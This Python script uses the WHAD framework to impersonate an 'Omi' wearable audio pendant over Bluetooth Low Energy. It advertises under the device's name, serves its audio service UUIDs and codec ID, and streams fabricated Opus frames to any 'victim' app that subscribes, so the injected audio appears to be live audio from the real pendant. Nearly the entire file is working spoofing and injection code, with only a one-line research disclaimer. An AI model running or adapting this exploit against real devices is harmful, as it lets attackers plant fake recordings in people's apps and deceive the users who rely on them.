#!/usr/bin/env python3
"""
Impersonate the Omi pendant to a victim central and stream fabricated audio.

The dongle runs as a BLE peripheral: it advertises as "Omi", presents the Omi
audio service (codec = Opus 16 kHz, CODEC_ID 21), and when the victim subscribes
to the audio-data characteristic it streams our frames in the Omi notification
framing ([seq_hi, seq_lo, index, payload...], index 0 = start of a codec frame).
To the victim's app this looks exactly like live audio from the real pendant.

Authorised research: run only against the owner's own victim simulation.

  --frames FILE   stream Opus packets from a length-prefixed .frames.bin
                  ([u8 size][frame] ... repeated). Omit for a placeholder stream.
  --name NAME     advertised name (default "Omi")
  --fps N         frames/sec pacing (default 50 = 20 ms Opus frames)
  --loop          repeat the clip until the victim disconnects
"""
import sys, time, argparse, threading

from whad.device import WhadDevice
from whad.ble import Peripheral, GenericProfile, AdvDataFieldList, AdvCompleteLocalName, AdvFlagsField
from whad.ble.profile import PrimaryService, Characteristic
from whad.ble.profile.attribute import UUID

CODEC_ID = 21  # Omi: Opus 16 kHz (firmware config.h CODEC_ID)

def omi_uuid(short): return UUID(f"19b1{short}-e8f2-537e-4f6c-d104768a1214")


def load_frames(path):
    """Read a length-prefixed frame file: [u8 size][size bytes] repeated."""
    data = open(path, "rb").read()
    frames, off = [], 0
    while off < len(data):
        size = data[off]; off += 1
        if size == 0 or off + size > len(data): break
        frames.append(data[off:off + size]); off += size
    return frames


def placeholder_frames(n=100):
    """Recognisable non-audio frames, just to prove the delivery channel."""
    return [bytes([0xAA, i & 0xff]) + b"VICTORY-FRAME" + bytes([i & 0xff]) for i in range(n)]


class OmiImpersonator(GenericProfile):
    audio = PrimaryService(
        uuid=omi_uuid("0000"),
        data=Characteristic(uuid=omi_uuid("0001"), notify=True, permissions=["read"]),
        codec=Characteristic(uuid=omi_uuid("0002"), value=bytes([CODEC_ID]), permissions=["read"]),
    )

    def configure(self, frames, fps, loop):
        self._frames = frames
        self._period = 1.0 / max(1, fps)
        self._loop = loop
        self._streaming = False

    def on_connect(self, conn_handle):
        print(f"[impersonator] victim CONNECTED (conn {conn_handle})")

    def on_characteristic_subscribed(self, service, characteristic, notification=False, indication=False):
        if characteristic.uuid == omi_uuid("0001") and not self._streaming:
            print("[impersonator] victim SUBSCRIBED to audioData -> streaming fabricated audio")
            self._streaming = True
            threading.Thread(target=self._stream, daemon=True).start()

    def on_characteristic_read(self, service, characteristic, offset=0, length=0):
        if characteristic.uuid == omi_uuid("0002"):
            print(f"[impersonator] victim read audioCodec -> {CODEC_ID} (Opus 16kHz)")

    def _stream(self):
        seq = 0
        rounds = 0
        while True:
            for pkt in self._frames:
                # omi framing: 2-byte seq, 1-byte index (0 = new codec frame), payload
                notif = bytes([(seq >> 8) & 0xff, seq & 0xff, 0x00]) + pkt
                try:
                    self.audio.data.value = notif  # GATT server notifies the subscriber
                except Exception as e:
                    print("[impersonator] notify stopped:", e); return
                seq += 1
                time.sleep(self._period)
            rounds += 1
            print(f"[impersonator] delivered clip ({len(self._frames)} frames, round {rounds})")
            if not self._loop:
                return
            time.sleep(0.5)


def main():
    p = argparse.ArgumentParser(description=__doc__)
    p.add_argument("-d", "--device", default="/dev/cu.usbmodemC143A4AE448B1")
    p.add_argument("--name", default="Omi")
    p.add_argument("--frames", default=None)
    p.add_argument("--fps", type=int, default=50)
    p.add_argument("--loop", action="store_true")
    p.add_argument("--timeout", type=float, default=120.0)
    args = p.parse_args()

    frames = load_frames(args.frames) if args.frames else placeholder_frames()
    print(f"[impersonator] loaded {len(frames)} frames "
          f"({'placeholder' if not args.frames else args.frames})")

    dev = WhadDevice.create(f"uart:{args.device}")
    profile = OmiImpersonator()
    profile.configure(frames, args.fps, args.loop)

    adv = AdvDataFieldList(AdvFlagsField(), AdvCompleteLocalName(args.name.encode()))
    periph = Peripheral(dev, profile=profile, adv_data=adv)
    periph.start()
    print(f"[impersonator] advertising as '{args.name}' with the Omi audio service. "
          f"Waiting for the victim to connect (up to {args.timeout:.0f}s). Ctrl-C to stop.")
    try:
        t0 = time.time()
        while time.time() - t0 < args.timeout:
            time.sleep(0.5)
    except KeyboardInterrupt:
        pass
    finally:
        try: periph.stop()
        except Exception: pass
        dev.close()


if __name__ == "__main__":
    main()
